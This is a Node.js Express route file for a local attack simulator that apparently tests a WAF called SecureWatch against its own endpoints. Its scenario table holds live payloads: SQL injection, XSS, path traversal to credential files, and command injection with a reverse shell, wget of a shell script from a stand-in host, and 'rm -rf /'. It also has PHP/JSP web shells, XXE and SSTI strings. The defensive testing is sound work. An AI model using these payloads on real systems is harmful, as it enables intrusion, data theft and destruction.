const express = require('express');
const axios = require('axios');
const crypto = require('crypto');
const { getSimulatorLimits, clampIterations, clampDelayMs } = require('../security/simulatorLimits');
const { logSafeError } = require('../security/safeError');

const AttackLog = require('../models/AttackLog');

const router = express.Router();

const PORT = Number(process.env.PORT || 5000);
const BASE_URL = process.env.SIMULATOR_BASE_URL || `http://localhost:${PORT}`;
const SIMULATOR_LIMITS = getSimulatorLimits(process.env);
const REQUEST_TIMEOUT_MS = SIMULATOR_LIMITS.timeoutMs;
const MAX_ITERATIONS = SIMULATOR_LIMITS.maxIterations;

const RESERVED_TEST_NETWORKS = [
  '192.0.2',
  '198.51.100',
  '203.0.113'
];

function nowIso() {
  return new Date().toISOString();
}

function randomInt(min, max) {
  return Math.floor(Math.random() * (max - min + 1)) + min;
}

function generateAttackerIP() {
  const network = RESERVED_TEST_NETWORKS[randomInt(0, RESERVED_TEST_NETWORKS.length - 1)];
  return `${network}.${randomInt(2, 254)}`;
}

function generateRunId(prefix = 'run') {
  return `${prefix}-${Date.now()}-${crypto.randomBytes(4).toString('hex')}`;
}

function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

function safeStringify(value) {
  if (value === undefined) {
    return '';
  }

  if (value === null) {
    return 'null';
  }

  if (typeof value === 'string') {
    return value;
  }

  try {
    const json = JSON.stringify(value);

    if (json === undefined) {
      return String(value);
    }

    return json;
  } catch (error) {
    return String(value);
  }
}

function getHeader(headers, name) {
  const lowerName = String(name || '').toLowerCase();

  return Object.entries(headers || {}).find(([key]) => {
    return key.toLowerCase() === lowerName;
  })?.[1];
}

function isLocalUrl(url) {
  try {
    const parsed = new URL(url);

    return [
      'localhost',
      '127.0.0.1',
      '::1'
    ].includes(parsed.hostname);
  } catch (error) {
    return false;
  }
}

function buildLocalUrl(path) {
  return `${BASE_URL}${path}`;
}

function normalizeScenarioId(value) {
  return String(value || '')
    .trim()
    .toLowerCase()
    .replace(/\s+/g, '-')
    .replace(/_/g, '-');
}

const scenarios = {
  'sql-injection': {
    id: 'sql-injection',
    name: 'SQL Injection',
    shortName: 'SQLi',
    category: 'Injection',
    severity: 'critical',
    owasp: 'A03:2021 Injection',
    endpoint: '/api/test/sql',
    method: 'GET',
    queryKey: 'id',
    expectedDetection: 'SQL Injection',
    expectedAction: 'block_ip',
    description: 'Attempts to manipulate SQL query logic using boolean, UNION, stacked query, and database function payloads.',
    securityValue: 'Validates signature-based and normalized payload detection for classic injection attacks.',
    payloads: [
      '1 OR 1=1',
      "1' UNION SELECT null, username, password FROM users--",
      '1; DROP TABLE users;--',
      "1' OR '1'='1",
      '1 AND 1=2',
      "1' AND 1=1--",
      "1' AND 1=2--",
      "1' OR 1=1 LIMIT 1--",
      "1' AND extractvalue(1, concat(0x7e, (SELECT @@version)))--",
      "1' UNION SELECT null, null, null--"
    ]
  },

  xss: {
    id: 'xss',
    name: 'Cross-Site Scripting',
    shortName: 'XSS',
    category: 'Client-Side Injection',
    severity: 'high',
    owasp: 'A03:2021 Injection',
    endpoint: '/api/test/comment',
    method: 'POST',
    bodyKey: 'comment',
    expectedDetection: 'XSS',
    expectedAction: 'block_request',
    description: 'Submits script tags, event handlers, JavaScript URLs, and HTML-based payloads.',
    securityValue: 'Shows detection of dangerous client-side code before it reaches the application endpoint.',
    payloads: [
      "<script>alert('XSS')</script>",
      "<img src=x onerror=alert('XSS')>",
      '<svg onload=alert("XSS")>',
      'javascript:alert("XSS")',
      "<iframe src='javascript:alert(1)'>",
      '<body onload=alert("XSS")>',
      '<input onfocus=alert("XSS") autofocus>',
      '<marquee onstart=alert("XSS")>',
      "<object data='javascript:alert(1)'>",
      "<embed src='javascript:alert(1)'>"
    ]
  },

  'path-traversal': {
    id: 'path-traversal',
    name: 'Path Traversal',
    shortName: 'Traversal',
    category: 'File Access',
    severity: 'critical',
    owasp: 'A01:2021 Broken Access Control',
    endpoint: '/api/test/file',
    method: 'GET',
    queryKey: 'file',
    expectedDetection: 'Path Traversal',
    expectedAction: 'block_ip',
    description: 'Attempts to access sensitive files using ../ traversal, encoded traversal, and OS-specific file paths.',
    securityValue: 'Validates deep decoding and path access protection.',
    payloads: [
      '../../../etc/passwd',
      '..\\..\\windows\\system32\\config\\sam',
      '..//..//..//etc/passwd',
      '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
      '..%2f..%2f..%2fetc%2fpasswd',
      '../../../../../../etc/passwd',
      '..\\..\\..\\windows\\win.ini',
      '/etc/passwd',
      'C:\\windows\\system32\\drivers\\etc\\hosts',
      '../../../../../../windows/system32/config/SAM'
    ]
  },

  'command-injection': {
    id: 'command-injection',
    name: 'Command Injection',
    shortName: 'Command Injection',
    category: 'Injection',
    severity: 'critical',
    owasp: 'A03:2021 Injection',
    endpoint: '/api/test/execute',
    method: 'POST',
    bodyKey: 'command',
    expectedDetection: 'Command Injection',
    expectedAction: 'block_ip',
    description: 'Attempts to chain shell metacharacters and operating system commands into a request parameter.',
    securityValue: 'Shows how the WAF detects dangerous shell syntax before the command reaches business logic.',
    payloads: [
      '127.0.0.1; cat /etc/passwd',
      '127.0.0.1 && whoami',
      '127.0.0.1 | dir',
      '127.0.0.1; rm -rf /',
      '127.0.0.1 && net user',
      '127.0.0.1 | cat /etc/shadow',
      '127.0.0.1; curl http://evil.test',
      '127.0.0.1 && powershell -Command "Get-Process"',
      '127.0.0.1 | wget http://evil.test/shell.sh',
      '127.0.0.1; bash -i >& /dev/tcp/192.0.2.10/4444 0>&1'
    ]
  },

  'brute-force': {
    id: 'brute-force',
    name: 'Brute Force Login',
    shortName: 'Brute Force',
    category: 'Authentication Abuse',
    severity: 'high',
    owasp: 'A07:2021 Identification and Authentication Failures',
    endpoint: '/api/test/login',
    method: 'POST',
    reuseIpByDefault: true,
    expectedDetection: 'Brute Force',
    expectedAction: 'block_request',
    description: 'Repeats failed login attempts from the same IP to trigger behavioral and strict rate-limiting controls.',
    securityValue: 'Validates behavior-based detection rather than only payload regex matching.',
    payloads: [
      { username: 'admin', password: 'password' },
      { username: 'admin', password: 'admin' },
      { username: 'admin', password: '123456' },
      { username: 'admin', password: 'qwerty' },
      { username: 'admin', password: 'letmein' },
      { username: 'admin', password: 'welcome' },
      { username: 'admin', password: 'pass123' },
      { username: 'admin', password: 'root' },
      { username: 'administrator', password: 'password1' },
      { username: 'admin', password: 'wrong-password' },
      { username: 'admin', password: 'wrong-password-2' },
      { username: 'admin', password: 'wrong-password-3' }
    ]
  },

  csrf: {
    id: 'csrf',
    name: 'CSRF Attempt',
    shortName: 'CSRF',
    category: 'Session Protection',
    severity: 'high',
    owasp: 'A01:2021 Broken Access Control',
    endpoint: '/api/site/update-profile',
    method: 'POST',
    expectedDetection: 'CSRF Attempt',
    expectedAction: 'block_request',
    description: 'Sends state-changing protected site requests without a CSRF token.',
    securityValue: 'Validates request validation for state-changing operations.',
    payloads: [
      { name: 'Mallory', email: 'mallory@example.test' },
      { name: 'Attacker', email: 'attacker@example.test' },
      { name: 'Injected User', email: 'injected@example.test' }
    ]
  },

  'rate-limit': {
    id: 'rate-limit',
    name: 'Rate Limit Abuse',
    shortName: 'Rate Limit',
    category: 'Abuse Prevention',
    severity: 'medium',
    owasp: 'A04:2021 Insecure Design',
    endpoint: '/api/test/login',
    method: 'POST',
    reuseIpByDefault: true,
    expectedDetection: 'Rate Limit Abuse',
    expectedAction: 'block_request',
    description: 'Sends repeated requests from the same source until the strict limiter responds.',
    securityValue: 'Validates request throttling and abuse prevention.',
    payloads: Array.from({ length: 15 }).map((_, index) => ({
      username: 'rate-user',
      password: `wrong-${index + 1}`
    }))
  },

  'file-upload': {
    id: 'file-upload',
    name: 'Malicious File Upload',
    shortName: 'File Upload',
    category: 'Malicious Upload',
    severity: 'high',
    owasp: 'A05:2021 Security Misconfiguration',
    endpoint: '/api/test/upload',
    method: 'POST',
    expectedDetection: 'File Upload Abuse',
    expectedAction: 'block_request',
    description: 'Attempts to upload dangerous file names and web shell content.',
    securityValue: 'Validates validation of uploaded file names and content.',
    payloads: [
      { filename: 'shell.php', content: '<?php system($_GET["cmd"]); ?>' },
      { filename: 'cmd.jsp', content: '<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>' },
      { filename: 'backdoor.phtml', content: '<?php passthru($_REQUEST["x"]); ?>' },
      { filename: 'invoice.pdf.exe', content: 'MZ executable content' },
      { filename: 'image.jpg.php', content: '<?php echo shell_exec("id"); ?>' }
    ]
  },

  xxe: {
    id: 'xxe',
    name: 'XML External Entity',
    shortName: 'XXE',
    category: 'XML External Entity',
    severity: 'critical',
    owasp: 'A05:2021 Security Misconfiguration',
    endpoint: '/api/test/xml',
    method: 'POST',
    contentType: 'application/xml',
    expectedDetection: 'XXE',
    expectedAction: 'block_ip',
    description: 'Submits XML documents with external entity declarations.',
    securityValue: 'Validates inspection of raw XML request bodies.',
    payloads: [
      '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><foo>&xxe;</foo>',
      '<!DOCTYPE data [ <!ENTITY file SYSTEM "file:///c:/windows/win.ini"> ]><data>&file;</data>',
      '<!DOCTYPE root [ <!ENTITY test PUBLIC "-//evil//DTD" "http://evil.test/evil.dtd"> ]><root>&test;</root>',
      '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php"> ]><foo>&xxe;</foo>'
    ]
  },

  'ldap-injection': {
    id: 'ldap-injection',
    name: 'LDAP Injection',
    shortName: 'LDAP',
    category: 'Injection',
    severity: 'high',
    owasp: 'A03:2021 Injection',
    endpoint: '/api/test/ldap',
    method: 'POST',
    bodyKey: 'filter',
    expectedDetection: 'LDAP Injection',
    expectedAction: 'block_request',
    description: 'Submits LDAP filter manipulation payloads.',
    securityValue: 'Shows that the rule engine is not limited to SQL and XSS.',
    payloads: [
      '*)(uid=*))(|(uid=*',
      '*)(&(objectClass=*))',
      'admin)(|(password=*))',
      '*)(&(userPassword=*))',
      'john*)(objectClass=*'
    ]
  },

  ssti: {
    id: 'ssti',
    name: 'Server-Side Template Injection',
    shortName: 'SSTI',
    category: 'Template Injection',
    severity: 'critical',
    owasp: 'A03:2021 Injection',
    endpoint: '/api/test/template',
    method: 'POST',
    bodyKey: 'template',
    expectedDetection: 'SSTI',
    expectedAction: 'block_ip',
    description: 'Submits template expressions and object traversal payloads.',
    securityValue: 'Validates detection of template execution attempts.',
    payloads: [
      '{{7*7}}',
      '${7*7}',
      '<%= 7 * 7 %>',
      '{{config.__class__.__init__.__globals__}}',
      "{{''.__class__.__mro__[1].__subclasses__()}}"
    ]
  },

  'nosql-injection': {
    id: 'nosql-injection',
    name: 'NoSQL Injection',
    shortName: 'NoSQL',
    category: 'Injection',
    severity: 'high',
    owasp: 'A03:2021 Injection',
    endpoint: '/api/test/nosql',
    method: 'POST',
    expectedDetection: 'NoSQL Injection',
    expectedAction: 'block_request',
    description: 'Submits MongoDB-style operator objects and JavaScript where clauses.',
    securityValue: 'Validates recursive JSON scanning for operator injection.',
    payloads: [
      { username: { $ne: null }, password: { $ne: null } },
      { username: 'admin', password: { $regex: '.*' } },
      { $where: 'this.username == "admin"' },
      { username: { $gt: '' }, password: { $gt: '' } },
      { role: { $in: ['admin', 'root'] } }
    ]
  },

  honeypot: {
    id: 'honeypot',
    name: 'Honeypot Reconnaissance',
    shortName: 'Honeypot',
    category: 'Reconnaissance',
    severity: 'critical',
    owasp: 'A01:2021 Broken Access Control',
    endpoint: '/admin/.env',
    method: 'GET',
    expectedDetection: 'Honeypot Access',
    expectedAction: 'block_ip',
    description: 'Requests endpoints that legitimate users should never access.',
    securityValue: 'Validates deception-based detection and automated blocking.',
    payloads: [
      '/admin/.env',
      '/phpmyadmin',
      '/.git/config',
      '/debug/console',
      '/server-status'
    ]
  }
};

const scenarioAliases = {
  sqli: 'sql-injection',
  sql: 'sql-injection',
  'sql injection': 'sql-injection',

  'cross-site-scripting': 'xss',
  'cross site scripting': 'xss',

  traversal: 'path-traversal',
  path: 'path-traversal',
  lfi: 'path-traversal',

  cmd: 'command-injection',
  command: 'command-injection',
  rce: 'command-injection',

  brute: 'brute-force',
  bruteforce: 'brute-force',
  login: 'brute-force',

  csrf: 'csrf',

  rate: 'rate-limit',
  ratelimit: 'rate-limit',
  'rate limit': 'rate-limit',

  upload: 'file-upload',
  'file upload': 'file-upload',

  xml: 'xxe',
  xxe: 'xxe',

  ldap: 'ldap-injection',

  template: 'ssti',
  ssti: 'ssti',

  nosql: 'nosql-injection',
  'no-sql': 'nosql-injection',

  honey: 'honeypot',
  honeypot: 'honeypot'
};

function resolveScenario(value) {
  const normalized = normalizeScenarioId(value);
  const aliasKey = String(value || '').trim().toLowerCase();

  const id = scenarios[normalized]
    ? normalized
    : scenarioAliases[normalized] || scenarioAliases[aliasKey];

  return id ? scenarios[id] : null;
}

function publicScenario(scenario) {
  return {
    id: scenario.id,
    name: scenario.name,
    shortName: scenario.shortName,
    category: scenario.category,
    severity: scenario.severity,
    owasp: scenario.owasp,
    endpoint: scenario.endpoint,
    method: scenario.method,
    payloadCount: scenario.payloads.length,
    expectedDetection: scenario.expectedDetection,
    expectedAction: scenario.expectedAction,
    description: scenario.description,
    securityValue: scenario.securityValue,
    reuseIpByDefault: Boolean(scenario.reuseIpByDefault)
  };
}

function buildRequestBody(scenario, payload) {
  if (scenario.id === 'brute-force' || scenario.id === 'rate-limit') {
    return payload;
  }

  if (scenario.id === 'csrf') {
    return payload;
  }

  if (scenario.id === 'file-upload') {
    return payload;
  }

  if (scenario.id === 'nosql-injection') {
    return payload;
  }

  if (scenario.bodyKey) {
    return {
      [scenario.bodyKey]: payload
    };
  }

  return payload;
}

function buildRequestUrl(scenario, payload) {
  if (scenario.id === 'honeypot') {
    return buildLocalUrl(payload);
  }

  const url = buildLocalUrl(scenario.endpoint);

  if (scenario.method === 'GET' && scenario.queryKey) {
    const parsed = new URL(url);
    parsed.searchParams.set(scenario.queryKey, payload);
    return parsed.toString();
  }

  return url;
}

function buildHeaders({
  attackerIP,
  runId,
  scenario,
  omitAcceptLanguage = true,
  includeOrigin = false,
  extraHeaders = {}
}) {
  const headers = {
    'User-Agent': 'SecureWatch-Simulator/2.0',
    Accept: 'application/json, text/plain, */*',
    'X-SecureWatch-Simulated-IP': attackerIP,
    'X-Forwarded-For': attackerIP,
    'X-Real-IP': attackerIP,
    'X-SecureWatch-Simulation': runId,
    ...extraHeaders
  };

  if (!omitAcceptLanguage) {
    headers['Accept-Language'] = 'en-US,en;q=0.8';
  }

  if (includeOrigin) {
    headers.Origin = 'http://evil.example.test';
  }

  if (scenario.contentType) {
    headers['Content-Type'] = scenario.contentType;
  } else if (scenario.method !== 'GET') {
    headers['Content-Type'] = 'application/json';
  }

  return headers;
}

function classifyOutcome(status, detected, blocked, rateLimited) {
  if (rateLimited) {
    return 'rate_limited';
  }

  if (blocked && status === 403) {
    return 'blocked';
  }

  if (detected) {
    return 'detected';
  }

  if (status >= 200 && status < 300) {
    return 'allowed';
  }

  if (status >= 400) {
    return 'application_rejected';
  }

  return 'unknown';
}

function evaluateResult({
  scenario,
  detected,
  blocked,
  rateLimited,
  incident
}) {
  const expectedDetection = String(scenario.expectedDetection || '').toLowerCase();

  const incidentAttackType = String(incident?.attackType || '').toLowerCase();
  const incidentAttackTypes = (incident?.attackTypes || []).map(item => String(item).toLowerCase());
  const behaviorFindings = (incident?.behaviorFindings || []).map(item => {
    return String(item.attackType || '').toLowerCase();
  });

  const matchedExpectedDetection =
    !expectedDetection ||
    incidentAttackType.includes(expectedDetection) ||
    incidentAttackTypes.some(item => item.includes(expectedDetection)) ||
    behaviorFindings.some(item => item.includes(expectedDetection)) ||
    detected;

  const expectedBlock =
    scenario.expectedAction === 'block_ip' ||
    scenario.expectedAction === 'block_request';

  const passed = expectedBlock
    ? detected && (blocked || rateLimited || matchedExpectedDetection)
    : detected || matchedExpectedDetection;

  return {
    passed,
    expectedDetection: scenario.expectedDetection,
    expectedAction: scenario.expectedAction,
    matchedExpectedDetection,
    expectedBlock,
    detected,
    blocked,
    rateLimited
  };
}

async function findIncidentForRequest({
  requestId,
  attackerIP,
  scenarioId
}) {
  if (requestId) {
    const byRequestId = await AttackLog.findOne({ requestId });

    if (byRequestId) {
      return byRequestId;
    }
  }

  const recentByIp = await AttackLog.find({ ip: attackerIP })
    .sort({ timestamp: -1 })
    .limit(5);

  return recentByIp.find(log => {
    const ageMs = Date.now() - new Date(log.timestamp).getTime();

    if (!Number.isFinite(ageMs) || ageMs > 30 * 1000) {
      return false;
    }

    if (scenarioId === 'honeypot') {
      return String(log.attackType || '').toLowerCase().includes('honeypot');
    }

    return true;
  }) || null;
}

function publicIncident(incident) {
  if (!incident) {
    return null;
  }

  return {
    _id: incident._id,
    requestId: incident.requestId,
    ip: incident.ip,
    attackType: incident.attackType,
    endpoint: incident.endpoint,
    method: incident.method,
    severity: incident.severity,
    score: incident.score,
    blocked: incident.blocked,
    actionTaken: incident.actionTaken,
    detectionSources: incident.detectionSources || [],
    matchedRules: incident.matchedRules || [],
    behaviorFindings: incident.behaviorFindings || [],
    evidence: incident.evidence || [],
    riskReasons: incident.riskReasons || [],
    mlProbability: incident.mlProbability || 0,
    recommendation: incident.recommendation || '',
    timestamp: incident.timestamp
  };
}

function compactIncident(incident) {
  if (!incident) {
    return null;
  }

  return {
    _id: incident._id,
    requestId: incident.requestId,
    attackType: incident.attackType,
    severity: incident.severity,
    score: incident.score,
    blocked: incident.blocked,
    actionTaken: incident.actionTaken,
    matchedRules: (incident.matchedRules || []).map(rule => rule.id).filter(Boolean),
    mlProbability: incident.mlProbability || 0
  };
}

function compactResult(result) {
  return {
    id: result.id,
    runId: result.runId,
    scenarioId: result.scenarioId,
    scenarioName: result.scenarioName,
    category: result.category,
    severity: result.severity,
    ip: result.ip,
    endpoint: result.endpoint,
    method: result.method,
    status: result.status,
    detected: result.detected,
    blocked: result.blocked,
    rateLimited: result.rateLimited,
    outcome: result.outcome,
    expectedDetection: result.expectedDetection,
    expectedAction: result.expectedAction,
    validation: result.validation,
    requestId: result.requestId,
    incident: compactIncident(result.incident),
    latencyMs: result.latencyMs,
    timestamp: result.timestamp,
    error: result.error || undefined
  };
}

async function sendScenarioPayloadUnsafe({
  scenario,
  payload,
  attackerIP,
  runId,
  iteration,
  options = {}
}) {
  const startedAt = Date.now();
  const url = buildRequestUrl(scenario, payload);

  if (!isLocalUrl(url)) {
    return {
      id: `${runId}-${iteration}`,
      runId,
      scenarioId: scenario.id,
      scenarioName: scenario.name,
      ip: attackerIP,
      targetUrl: url,
      payload: safeStringify(payload),
      status: 0,
      detected: false,
      blocked: false,
      rateLimited: false,
      outcome: 'invalid_target',
      validation: {
        passed: false,
        reason: 'Simulator is restricted to local SecureWatch targets.'
      },
      latencyMs: 0,
      timestamp: nowIso()
    };
  }

  const headers = buildHeaders({
    attackerIP,
    runId,
    scenario,
    omitAcceptLanguage: options.omitAcceptLanguage !== false,
    includeOrigin: Boolean(options.includeOrigin),
    extraHeaders: options.extraHeaders || {}
  });

  let response;

  if (scenario.method === 'GET') {
    response = await axios.get(url, {
      headers,
      timeout: REQUEST_TIMEOUT_MS,
      validateStatus: () => true
    });
  } else {
    const requestBody = scenario.contentType
      ? payload
      : buildRequestBody(scenario, payload);

    response = await axios({
      method: scenario.method,
      url,
      data: requestBody,
      headers,
      timeout: REQUEST_TIMEOUT_MS,
      validateStatus: () => true
    });
  }

  const requestId =
    getHeader(response.headers, 'x-request-id') ||
    response.data?.requestId ||
    '';

  const secureWatchDetected = getHeader(response.headers, 'x-securewatch-detected') === 'true';
  const blocked = response.status === 403;
  const rateLimited = response.status === 429;
  const detected = secureWatchDetected || blocked || rateLimited;

  const incident = await findIncidentForRequest({
    requestId,
    attackerIP,
    scenarioId: scenario.id
  });

  const validation = evaluateResult({
    scenario,
    detected,
    blocked,
    rateLimited,
    incident
  });

  return {
    id: `${runId}-${iteration}`,
    runId,
    scenarioId: scenario.id,
    scenarioName: scenario.name,
    category: scenario.category,
    severity: scenario.severity,
    ip: attackerIP,
    targetUrl: url,
    endpoint: scenario.id === 'honeypot' ? payload : scenario.endpoint,
    method: scenario.method,
    payload: safeStringify(payload),
    status: response.status,
    detected,
    blocked,
    rateLimited,
    outcome: classifyOutcome(response.status, detected, blocked, rateLimited),
    expectedDetection: scenario.expectedDetection,
    expectedAction: scenario.expectedAction,
    validation,
    responsePreview: safeStringify(response.data).slice(0, 500),
    requestId,
    incident: publicIncident(incident),
    latencyMs: Date.now() - startedAt,
    timestamp: nowIso()
  };
}

async function sendScenarioPayload({
  scenario,
  payload,
  attackerIP,
  runId,
  iteration,
  options = {}
}) {
  try {
    return await sendScenarioPayloadUnsafe({
      scenario,
      payload,
      attackerIP,
      runId,
      iteration,
      options
    });
  } catch (error) {
    const response = error.response;
    const status = response?.status || 0;

    const requestId =
      getHeader(response?.headers, 'x-request-id') ||
      response?.data?.requestId ||
      '';

    const secureWatchDetected = getHeader(response?.headers, 'x-securewatch-detected') === 'true';
    const blocked = status === 403;
    const rateLimited = status === 429;
    const detected = secureWatchDetected || blocked || rateLimited;

    let incident = null;

    try {
      incident = await findIncidentForRequest({
        requestId,
        attackerIP,
        scenarioId: scenario.id
      });
    } catch (incidentError) {
      incident = null;
    }

    const validation = evaluateResult({
      scenario,
      detected,
      blocked,
      rateLimited,
      incident
    });

    return {
      id: `${runId}-${iteration}`,
      runId,
      scenarioId: scenario.id,
      scenarioName: scenario.name,
      category: scenario.category,
      severity: scenario.severity,
      ip: attackerIP,
      targetUrl: buildRequestUrl(scenario, payload),
      endpoint: scenario.id === 'honeypot' ? payload : scenario.endpoint,
      method: scenario.method,
      payload: safeStringify(payload),
      status,
      detected,
      blocked,
      rateLimited,
      outcome: classifyOutcome(status, detected, blocked, rateLimited),
      expectedDetection: scenario.expectedDetection,
      expectedAction: scenario.expectedAction,
      validation,
      error: error.message,
      requestId,
      incident: publicIncident(incident),
      latencyMs: 0,
      timestamp: nowIso()
    };
  }
}

function summarizeResults(results) {
  const total = results.length;
  const detected = results.filter(result => result.detected).length;
  const blocked = results.filter(result => result.blocked).length;
  const rateLimited = results.filter(result => result.rateLimited).length;
  const passed = results.filter(result => result.validation?.passed).length;
  const failed = total - passed;
  const allowed = results.filter(result => result.outcome === 'allowed').length;
  const averageLatencyMs = total === 0
    ? 0
    : Math.round(results.reduce((sum, result) => sum + Number(result.latencyMs || 0), 0) / total);

  const byScenario = {};

  results.forEach(result => {
    if (!byScenario[result.scenarioId]) {
      byScenario[result.scenarioId] = {
        scenarioId: result.scenarioId,
        scenarioName: result.scenarioName,
        total: 0,
        detected: 0,
        blocked: 0,
        rateLimited: 0,
        passed: 0,
        failed: 0
      };
    }

    const row = byScenario[result.scenarioId];

    row.total += 1;
    if (result.detected) row.detected += 1;
    if (result.blocked) row.blocked += 1;
    if (result.rateLimited) row.rateLimited += 1;
    if (result.validation?.passed) row.passed += 1;
    if (!result.validation?.passed) row.failed += 1;
  });

  return {
    total,
    detected,
    blocked,
    rateLimited,
    allowed,
    successful: allowed,
    passed,
    failed,
    detectionRate: total ? Number(((detected / total) * 100).toFixed(1)) : 0,
    blockRate: total ? Number(((blocked / total) * 100).toFixed(1)) : 0,
    validationPassRate: total ? Number(((passed / total) * 100).toFixed(1)) : 0,
    averageLatencyMs,
    byScenario: Object.values(byScenario)
  };
}

async function runScenario({
  scenario,
  payloads,
  runId,
  reuseIp,
  delayMs,
  options
}) {
  const results = [];
  const sharedAttackerIP = generateAttackerIP();

  for (let index = 0; index < payloads.length; index += 1) {
    const payload = payloads[index];
    const attackerIP = reuseIp ? sharedAttackerIP : generateAttackerIP();

    const result = await sendScenarioPayload({
      scenario,
      payload,
      attackerIP,
      runId,
      iteration: index + 1,
      options
    });

    results.push(result);

    if (delayMs > 0 && index < payloads.length - 1) {
      await sleep(delayMs);
    }
  }

  return results;
}

router.get('/scenarios', (req, res) => {
  const list = Object.values(scenarios).map(publicScenario);

  res.json({
    count: list.length,
    scenarios: list
  });
});

router.get('/lab', (req, res) => {
  const list = Object.values(scenarios).map(scenario => ({
    ...publicScenario(scenario),
    samplePayloads: scenario.payloads.slice(0, 3).map(safeStringify)
  }));

  res.json({
    name: 'SecureWatch Security Validation',
    description: 'Controlled local attack simulation module for validating detection, scoring, logging, and blocking.',
    target: BASE_URL,
    safety: {
      localOnly: true,
      externalTargetsAllowed: false,
      fakeAttackerIPs: true,
      intendedUse: 'controlled security validation and local defensive testing.'
    },
    endpoints: {
      scenarios: 'GET /api/simulator/scenarios',
      legacyAttack: 'POST /api/simulator/attack',
      runScenario: 'POST /api/simulator/run',
      runAll: 'POST /api/simulator/run-all'
    },
    scenarios: list
  });
});

router.post('/attack', async (req, res) => {
  try {
    const {
      attackType,
      targetUrl,
      reuseIp,
      delayMs,
      payloadLimit
    } = req.body;

    if (!attackType) {
      return res.status(400).json({
        error: 'attackType is required'
      });
    }

    const scenario = resolveScenario(attackType);

    if (!scenario) {
      return res.status(400).json({
        error: 'Unknown attack type',
        availableAttackTypes: Object.keys(scenarios)
      });
    }

    if (targetUrl && !isLocalUrl(targetUrl)) {
      return res.status(400).json({
        error: 'For safety, the simulator only supports local SecureWatch targets.'
      });
    }

    const limit = payloadLimit
      ? clampIterations(payloadLimit)
      : scenario.payloads.length;

    const payloads = scenario.payloads.slice(0, limit);
    const runId = generateRunId(scenario.id);

    const results = await runScenario({
      scenario,
      payloads,
      runId,
      reuseIp: reuseIp !== undefined ? Boolean(reuseIp) : Boolean(scenario.reuseIpByDefault),
      delayMs: clampDelayMs(delayMs, SIMULATOR_LIMITS.maxDelayMs),
      options: {
        includeOrigin: scenario.id === 'csrf'
      }
    });

    res.json({
      message: 'Attack simulation completed',
      runId,
      scenario: publicScenario(scenario),
      summary: summarizeResults(results),
      results
    });
  } catch (error) {
    logSafeError('Simulator request failed', error, req.id);

    res.status(500).json({
      error: 'Simulator operation could not be completed.'
    });
  }
});

router.post('/run', async (req, res) => {
  try {
    const {
      scenarioId,
      attackType,
      payload,
      payloadIndex,
      iterations,
      reuseIp,
      delayMs,
      omitAcceptLanguage,
      includeOrigin,
      extraHeaders
    } = req.body;

    const scenario = resolveScenario(scenarioId || attackType);

    if (!scenario) {
      return res.status(400).json({
        error: 'scenarioId or attackType is required',
        availableScenarios: Object.keys(scenarios)
      });
    }

    let payloads;

    if (payload !== undefined) {
      payloads = [payload];
    } else if (payloadIndex !== undefined) {
      const index = Number.parseInt(payloadIndex, 10);

      if (!Number.isFinite(index) || index < 0 || index >= scenario.payloads.length) {
        return res.status(400).json({
          error: `payloadIndex must be between 0 and ${scenario.payloads.length - 1}`
        });
      }

      payloads = [scenario.payloads[index]];
    } else {
      const count = clampIterations(iterations || scenario.payloads.length);
      payloads = scenario.payloads.slice(0, count);
    }

    const runId = generateRunId(scenario.id);

    const results = await runScenario({
      scenario,
      payloads,
      runId,
      reuseIp: reuseIp !== undefined ? Boolean(reuseIp) : Boolean(scenario.reuseIpByDefault),
      delayMs: clampDelayMs(delayMs, SIMULATOR_LIMITS.maxDelayMs),
      options: {
        omitAcceptLanguage,
        includeOrigin: includeOrigin !== undefined ? Boolean(includeOrigin) : scenario.id === 'csrf',
        extraHeaders: extraHeaders || {}
      }
    });

    res.json({
      message: 'Validation scenario completed',
      runId,
      scenario: publicScenario(scenario),
      summary: summarizeResults(results),
      results
    });
  } catch (error) {
    logSafeError('Simulator validation failed', error, req.id);

    res.status(500).json({
      error: 'Simulator operation could not be completed.'
    });
  }
});

router.post('/run-all', async (req, res) => {
  try {
    const {
      scenarioIds,
      payloadLimit,
      delayMs,
      reuseIp,
      includeDetails
    } = req.body || {};

    const selectedScenarios = Array.isArray(scenarioIds) && scenarioIds.length > 0
      ? scenarioIds
          .map(resolveScenario)
          .filter(Boolean)
      : Object.values(scenarios);

    if (selectedScenarios.length === 0) {
      return res.status(400).json({
        error: 'No valid scenarios selected.'
      });
    }

    const runId = generateRunId('full-validation');
    const allResults = [];

    for (const scenario of selectedScenarios) {
      const limit = payloadLimit
        ? clampIterations(payloadLimit)
        : Math.min(scenario.payloads.length, 5);

      const payloads = scenario.payloads.slice(0, limit);

      const results = await runScenario({
        scenario,
        payloads,
        runId,
        reuseIp: reuseIp !== undefined ? Boolean(reuseIp) : Boolean(scenario.reuseIpByDefault),
        delayMs: clampDelayMs(delayMs, SIMULATOR_LIMITS.maxDelayMs),
        options: {
          includeOrigin: scenario.id === 'csrf'
        }
      });

      allResults.push(...results);
    }

    const shapedResults = includeDetails === true
      ? allResults
      : allResults.map(compactResult);

    res.json({
      message: 'Full security validation completed',
      runId,
      compact: includeDetails !== true,
      scenarioCount: selectedScenarios.length,
      scenarios: selectedScenarios.map(publicScenario),
      summary: summarizeResults(allResults),
      results: shapedResults
    });
  } catch (error) {
    logSafeError('Simulator full validation failed', error, req.id);

    res.status(500).json({
      error: 'Simulator operation could not be completed.'
    });
  }
});

module.exports = router;